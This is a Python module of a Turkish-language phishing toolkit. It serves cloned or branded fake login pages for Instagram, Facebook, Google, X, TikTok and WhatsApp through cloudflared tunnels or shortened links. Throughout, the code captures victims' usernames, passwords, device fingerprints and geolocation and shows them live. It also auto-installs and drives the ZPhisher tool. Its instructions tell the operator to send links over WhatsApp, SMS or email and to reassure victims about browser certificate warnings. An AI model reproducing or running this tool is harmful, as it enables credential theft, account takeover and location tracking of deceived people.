#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PHISHING MODÜLÜ
Kendi gömülü form yakalayıcı (phishing.py) + isteğe bağlı harici ZPhisher.

V2.200.0:
  • Gömülü mod artık markaya özel gerçekçi şablon kullanır (phishing_sablon.py).
  • "Ayrıntılı Ayar" ekranı: başlık, buton, renk, logo, yönlendirme, alanlar...
  • Yakalanan veriler düzenli tablo halinde gösterilir.
  • Harici ZPhisher (htr-tech/zphisher) PTY ile gerçekten çalıştırılır.
"""

import os
import re
import shutil
import socket
import subprocess
import time

import phishing
import phishing_sablon

ZPHISHER_DIZIN = os.path.expanduser("~/zphisher")
ZPHISHER_REPO = "https://github.com/htr-tech/zphisher.git"
GOMULU_PORT = 8080

# (marka, yönlendirme, klonlanacak GERÇEK login URL'si, link yolu, ZPhisher menü kodu)
# ZPhisher menü kodu: ana menüde site numarası (PTY ile beslenir)
MARKALAR = {
    "1": ("Instagram", "https://www.instagram.com",
          "https://www.instagram.com/accounts/login/", "/accounts/login/", "2"),  # V2.400.10: Gerçek klon kullanılacak
    "2": ("Facebook", "https://www.facebook.com",
          "https://www.facebook.com/login", "/login", "1"),
    "3": ("Google", "https://accounts.google.com",
          "https://accounts.google.com/signin", "/signin", "3"),
    "4": ("X (Twitter)", "https://x.com",
          "https://x.com/i/flow/login", "/i/flow/login", "8"),
    "5": ("TikTok", "https://www.tiktok.com",
          "https://www.tiktok.com/login/phone-or-email", "/login/phone-or-email", "10"),
    "6": ("WhatsApp", "https://web.whatsapp.com",
          None, "/", "34"),  # V2.400.7: Klon yerine marka şablonu (daha güvenilir)
}


def _kurulum_kontrol():
    return os.path.exists(os.path.join(ZPHISHER_DIZIN, "zphisher.sh"))


def _kurulum():
    from rich.console import Console
    console = Console()
    console.print("\n[bold #ff1744]🎣 ZPHISHER KURULUMU[/]")
    if _kurulum_kontrol():
        console.print(f"  [bold #00ff41]✔[/] Zaten kurulu: {ZPHISHER_DIZIN}")
        return True
    console.print("  [bold #ffe600]⏳[/] İndiriliyor...")
    try:
        p = subprocess.run(
            ["git", "clone", "--depth", "1", ZPHISHER_REPO, ZPHISHER_DIZIN],
            capture_output=True, text=True, timeout=120,
        )
        if p.returncode != 0:
            console.print(f"  [bold #ff1744]✘[/] {p.stderr[:200]}")
            return False
        os.chmod(os.path.join(ZPHISHER_DIZIN, "zphisher.sh"), 0o755)
    except Exception as e:
        console.print(f"  [bold #ff1744]✘[/] {e}")
        return False
    console.print("  [bold #00ff41]✔[/] İndirildi")
    return True


def _sunucu_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


# ═══════════════════════ AYRINTILI AYAR ═══════════════════════
def _ayar_ekrani(console):
    """Kullanıcının her detayı ayarladığı ekran. Ayarlar .phishing_ayar.json'a yazılır."""
    from rich.panel import Panel
    from rich import box
    while True:
        a = phishing.ayar_yukle()
        console.clear()
        metin = (
            "[bold #ff1744]🎛  AYRINTILI PHISHING AYARI[/]\n\n"
            "  Boş bırakılan alan = varsayılan (marka şablonu)\n\n"
            f"  [bold #ff1744][1][/]  Başlık        : {a.get('baslik', '—')}\n"
            f"  [bold #ff1744][2][/]  Alt metin     : {a.get('alt_metin', '—')}\n"
            f"  [bold #ff1744][3][/]  Buton metni   : {a.get('buton', '—')}\n"
            f"  [bold #ff1744][4][/]  Vurgu rengi   : {a.get('vurgu', '—')}\n"
            f"  [bold #ff1744][5][/]  Arka plan     : {a.get('arka', '—')}\n"
            f"  [bold #ff1744][6][/]  Logo URL      : {a.get('logo', '—')}\n"
            f"  [bold #ff1744][7][/]  Yönlendirme   : {a.get('yonlendirme', '—')}\n"
            f"  [bold #ff1744][8][/]  Ekstra HTML   : {'var' if a.get('ekstra') else '—'}\n"
            f"  [bold #ffe600][9][/]  Ayarları SIFIRLA\n"
            f"  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="PHISHING AYARI", box=box.DOUBLE,
                            border_style="bold #ff1744", padding=(1, 2)))
        secim = console.input("[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        if secim == "9":
            phishing.ayar_kaydet({})
            console.print("  [bold #00ff41]✔ Ayarlar sıfırlandı.[/]")
            time.sleep(1)
            continue
        anahtar = {"1": "baslik", "2": "alt_metin", "3": "buton", "4": "vurgu",
                   "5": "arka", "6": "logo", "7": "yonlendirme", "8": "ekstra"}.get(secim)
        if not anahtar:
            continue
        deger = console.input(f"  {anahtar} (boş=sil): ").strip()
        if deger:
            a[anahtar] = deger
        else:
            a.pop(anahtar, None)
        phishing.ayar_kaydet(a)
        console.print("  [bold #00ff41]✔ Kaydedildi.[/]")
        time.sleep(0.7)


# ═══════════════════════ CANLI ÇIKTI (DÜZENLİ) ═══════════════════════
def _olay_yazdir(console, z, c, k):
    """Tek bir olay grubunu düzenli yazdır (ziyaret/cihaz/kimlik)."""
    from rich.table import Table
    from rich import box

    if z:
        console.print(f"  [dim]👁  ZİYARET[/] [bold]{z['zaman']}[/] {z['ip']} {z.get('yol', '')}")
    if c:
        t = Table(box=box.SIMPLE, show_header=False, padding=(0, 1))
        t.add_column(style="cyan", no_wrap=True)
        t.add_column(style="white")
        t.add_row("📱 CİHAZ", f"{c['ip']}  {c.get('zaman', '')}")
        for etiket, anahtar in (("Ekran", "ekran"), ("Dil", "dil"), ("TZ", "tz"),
                                ("Platform", "platform"), ("GPU", "gpu"),
                                ("Pencere", "pencere"), ("Referrer", "referrer")):
            if c.get(anahtar):
                t.add_row(f"  {etiket}", str(c[anahtar])[:60])
        konum = c.get("konum")
        if konum:
            t.add_row("  📍 KONUM", f"{konum.get('lat')}, {konum.get('lon')} "
                                    f"(±{konum.get('hassas', '?')}m) {konum.get('kaynak', '')}")
        elif c.get("konum_hata"):
            t.add_row("  📍 KONUM", f"yok: {c['konum_hata'][:40]}")
        console.print(t)
    if k:
        t = Table(box=box.SIMPLE, show_header=False, padding=(0, 1))
        t.add_column(style="bold #00ff41", no_wrap=True)
        t.add_column(style="bold white")
        t.add_row("✔ KİMLİK", f"{k['zaman']}  {k['ip']}")
        t.add_row("  Kullanıcı", str(k.get("kullanici", "")))
        t.add_row("  Şifre", str(k.get("sifre", "")))
        ekstra = {a: d for a, d in (k.get("alanlar") or {}).items()
                  if a not in ("kullanici", "sifre") and d not in ("", None)}
        for a, d in list(ekstra.items())[:12]:
            t.add_row(f"  {a}", str(d)[:60])
        console.print(t)


def _gomulu_calistir(console, marka, yonlendirme, klon_url=None, yol="/"):
    """Sunucuyu başlat (klon varsa orijinal sayfa), yakalananları canlı göster.

    V2.400.0: Klon alınamazsa otomatik olarak marka şablonuna düşer.
    """
    ayar = phishing.ayar_yukle()
    yonlendirme = ayar.get("yonlendirme") or yonlendirme

    # V2.400.0: Klon alımını önce dene, başarısızsa marka şablonuna düş
    klon_sayfa = phishing.klon_al(klon_url) if klon_url else None
    if klon_url and not klon_sayfa:
        console.print(f"  [bold #ffe600]⚠ {marka} klonu alınamadı — marka şablonu kullanılacak[/]")
        klon_url = None  # şablon moduna geç

    mod = "ORİJİNAL SAYFA KLONU" if klon_url else "MARKA ŞABLONU"
    console.print(f"\n[bold #ff1744]🎣 {marka} — {mod}[/]")
    try:
        # V2.400.0: klon_sayfa'yı doğrudan geçir (tekrar indirmesin)
        sunucu, _, url, klon_var = phishing.baslat(
            marka, yonlendirme, GOMULU_PORT, klon_url=klon_url, ayar=ayar,
            onceden_klon=klon_sayfa)
    except OSError as e:
        console.print(f"  [bold #ff1744]✘ Sunucu başlatılamadı: {e}[/]")
        return
    gercek_port = sunucu.server_address[1]
    if gercek_port != GOMULU_PORT:
        console.print(f"  [bold #ffe600]⚠ Port {GOMULU_PORT} doluydu → {gercek_port}[/]")

    console.print("\n  [bold #ffe600]Link biçimi:[/]")
    console.print("    [bold #ff1744][1][/]  🌐 HTTPS tünel (cloudflared — gerçek https)")
    console.print("    [bold #ff1744][2][/]  🔗 Kısa link (tinyurl)")
    console.print(f"    [bold #ff1744][3][/]  🏠 Yerel IP ({url})")
    secim = console.input("  → ").strip() or "1"

    paylas = url
    tunel_proc = None
    if secim == "1":
        console.print("  [bold #ffe600]⏳ Tünel açılıyor (DNS yayılımı bekleniyor)...[/]")
        sonuc = phishing.tunel_baslat(gercek_port)
        if sonuc:
            taban, tunel_proc = sonuc
            paylas = taban.rstrip("/") + yol
            console.print("  [bold #00ff41]✔ HTTPS tünel hazır ve doğrulandı[/]")
        else:
            console.print("  [bold #ff1744]✘ Tünel açılamadı (cloudflared yok/başarısız)[/]")
            paylas = url
    elif secim == "2":
        sonuc = phishing.tunel_baslat(gercek_port)
        if sonuc:
            taban, tunel_proc = sonuc
            paylas = phishing.kisalt(taban.rstrip("/") + yol)
        else:
            paylas = phishing.kisalt(url)

    console.print(f"\n  [bold #00e5ff]📎 GÖNDERİLECEK LİNK:[/] [bold]{paylas}[/]")
    console.print("  [dim]💡 Not: trycloudflare.com linkleri HTTPS kullanır ancak sertifika")
    console.print("     geçici olduğu için tarayıcı 'Bağlantı Güvenli Değil' uyarısı gösterebilir.")
    console.print("     [bold]Bu normaldir![/] 'Gelişmiş' → 'Devam et' diyerek sayfayı açabilirsiniz.")
    console.print("     Linki WhatsApp/SMS/E-posta ile gönderin. Ctrl+C ile durdur.\n")
    phishing.Yakalayici.yakalanan.clear()
    phishing.Yakalayici.ziyaretler.clear()
    phishing.Yakalayici.cihazlar.clear()
    try:
        while True:
            if phishing.Yakalayici.olay.wait(timeout=1):
                phishing.Yakalayici.olay.clear()
                zs = list(phishing.Yakalayici.ziyaretler)
                cs = list(phishing.Yakalayici.cihazlar)
                ks = list(phishing.Yakalayici.yakalanan)
                phishing.Yakalayici.ziyaretler.clear()
                phishing.Yakalayici.cihazlar.clear()
                phishing.Yakalayici.yakalanan.clear()
                for i in range(max(len(zs), len(cs), len(ks))):
                    _olay_yazdir(console,
                                 zs[i] if i < len(zs) else None,
                                 cs[i] if i < len(cs) else None,
                                 ks[i] if i < len(ks) else None)
    except KeyboardInterrupt:
        console.print("\n  [bold #ffe600]⏹ Sunucu durduruldu.[/]")
    finally:
        phishing.durdur(sunucu)
        if tunel_proc:
            try:
                tunel_proc.terminate()
            except Exception:
                pass


# ═══════════════════════ HARİCİ ZPHISHER (PTY) ═══════════════════════
def _harici_calistir(profil, console, marka_kodu="2"):
    """ZPhisher'ı gerçek PTY ile çalıştır; menü seçimlerini otomatik besle.

    ZPhisher tamamen etkileşimli (argüman yok). `script` ile PTY açıp
    sırayla: site → alt menü(1) → tünel(2=cloudflared) → mask(N) tuşlarını
    zamanlı gönderiyoruz. Çıktı canlı akar.
    """
    if not _kurulum_kontrol() and not _kurulum():
        return
    if not shutil.which("script"):
        console.print("  [bold #ff1744]✘ 'script' yok. Termux: pkg install util-linux[/]")
        return
    console.print(f"\n[bold #ff1744]🎣 HARİCİ ZPHISHER — {profil}[/]")
    console.print("  [dim]ZPhisher açılıyor; menüler otomatik seçiliyor...[/]\n")

    # Beslenecek tuş dizisi: site kodu, alt menü 1, tünel 2 (cloudflared), mask N
    tuslar = f"{marka_kodu}\n1\n2\nN\n"
    cmd = ["script", "-qc", "bash zphisher.sh", "/dev/null"]
    try:
        proc = subprocess.Popen(cmd, cwd=ZPHISHER_DIZIN,
                                stdin=subprocess.PIPE,
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                text=True, bufsize=1)
    except Exception as e:
        console.print(f"  [bold #ff1744]✘ {e}[/]")
        return

    # Tuşları gecikmeli besle (menülerin çizilmesi için)
    def _besle():
        try:
            for t in tuslar:
                time.sleep(1.2)
                proc.stdin.write(t)
                proc.stdin.flush()
        except Exception:
            pass
    import threading
    threading.Thread(target=_besle, daemon=True).start()

    try:
        for satir in proc.stdout:
            console.print(satir.rstrip("\n"), highlight=False)
    except KeyboardInterrupt:
        pass
    finally:
        try:
            proc.terminate()
        except Exception:
            pass
    console.print("\n  [bold #ffe600]⏹ ZPhisher durduruldu.[/]")


def _klon_yonetimi(console):
    """V2.400.2: Kayıtlı klonları yönet (listele, sil, temizle)."""
    from rich.panel import Panel
    from rich import box
    while True:
        console.clear()
        klonlar = phishing.klon_onbellek_listesi()
        klon_satirlari = "\n".join(f"    • {k}" for k in klonlar) if klonlar else "    ( Yok )"
        metin = (
            "[bold #ff1744]💾 KLON ÖNBELLEK YÖNETİMİ[/]\n\n"
            f"  Kayıtlı klonlar: [bold]{len(klonlar)}[/]\n\n"
            f"{klon_satirlari}\n\n"
            "  [bold #ff1744][1][/]  Tümünü sil (yeniden indirilecek)\n"
            "  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="KLON ÖNBELLEK", box=box.DOUBLE,
                            border_style="bold #ff1744", padding=(1, 2)))
        secim = console.input("  → ").strip()
        if secim == "0":
            return
        if secim == "1":
            import shutil
            if os.path.exists(phishing.KLON_DIZIN):
                shutil.rmtree(phishing.KLON_DIZIN)
                console.print("  [bold #00ff41]✔ Tüm klonlar silindi.[/]")
            time.sleep(1)


def ekran_zphisher():
    from rich.console import Console
    from rich.panel import Panel
    from rich import box

    console = Console()
    BASLIK = "bold #ff1744"

    while True:
        console.clear()
        marka_satirlari = "\n".join(
            f"  [bold #ff1744][{k}][/]  {v[0]}" for k, v in MARKALAR.items()
        )
        metin = (
            f"[{BASLIK}]🎣 PHISHING[/{BASLIK}]\n\n"
            "  Orijinal site klonu / marka şablonu — bilgiler bize gelir\n\n"
            f"{marka_satirlari}\n"
            "  [bold #ff1744][7][/]  🔧 Harici ZPhisher (zero-click)\n"
            "  [bold #ff1744][8][/]  🌐 Özel URL klonla\n"
            "  [bold #00e5ff][9][/]  🎛  Ayrıntılı Ayar (her detay)\n"
            "  [bold #ffe600][C][/]  💾 Klon Önbellek Yönetimi\n"
            "  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="PHISHING — FORM YAKALAMA",
                            box=box.DOUBLE, border_style="bold #ff1744", padding=(1, 2),
                            width=80))
        secim = console.input("\n[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        if secim in MARKALAR:
            marka, yonlendirme, klon_url, yol, _ = MARKALAR[secim]
            _gomulu_calistir(console, marka, yonlendirme, klon_url, yol)
            console.input("\n[bold #ffe600]Menüye dönmek için Enter...[/]")
        elif secim == "8":
            url = console.input("Klonlanacak login URL: ").strip()
            if url:
                _gomulu_calistir(console, "Giriş", url, url)
                console.input("\n[bold #ffe600]Enter...[/]")
        elif secim == "9":
            _ayar_ekrani(console)
        elif secim.upper() == "C":
            _klon_yonetimi(console)
        elif secim == "7":
            console.print("\n  [bold #ffe600]Hangi marka için harici ZPhisher?[/]")
            for k, v in MARKALAR.items():
                console.print(f"    [{k}] {v[0]}")
            ms = console.input("  → ").strip()
            if ms in MARKALAR:
                marka, _, _, _, kod = MARKALAR[ms]
                profil = console.input("Profil (ios/android): ").strip() or "ios"
                _harici_calistir(profil, console, kod)
            console.input("\n[bold #ffe600]Enter...[/]")


if __name__ == "__main__":
    ekran_zphisher()
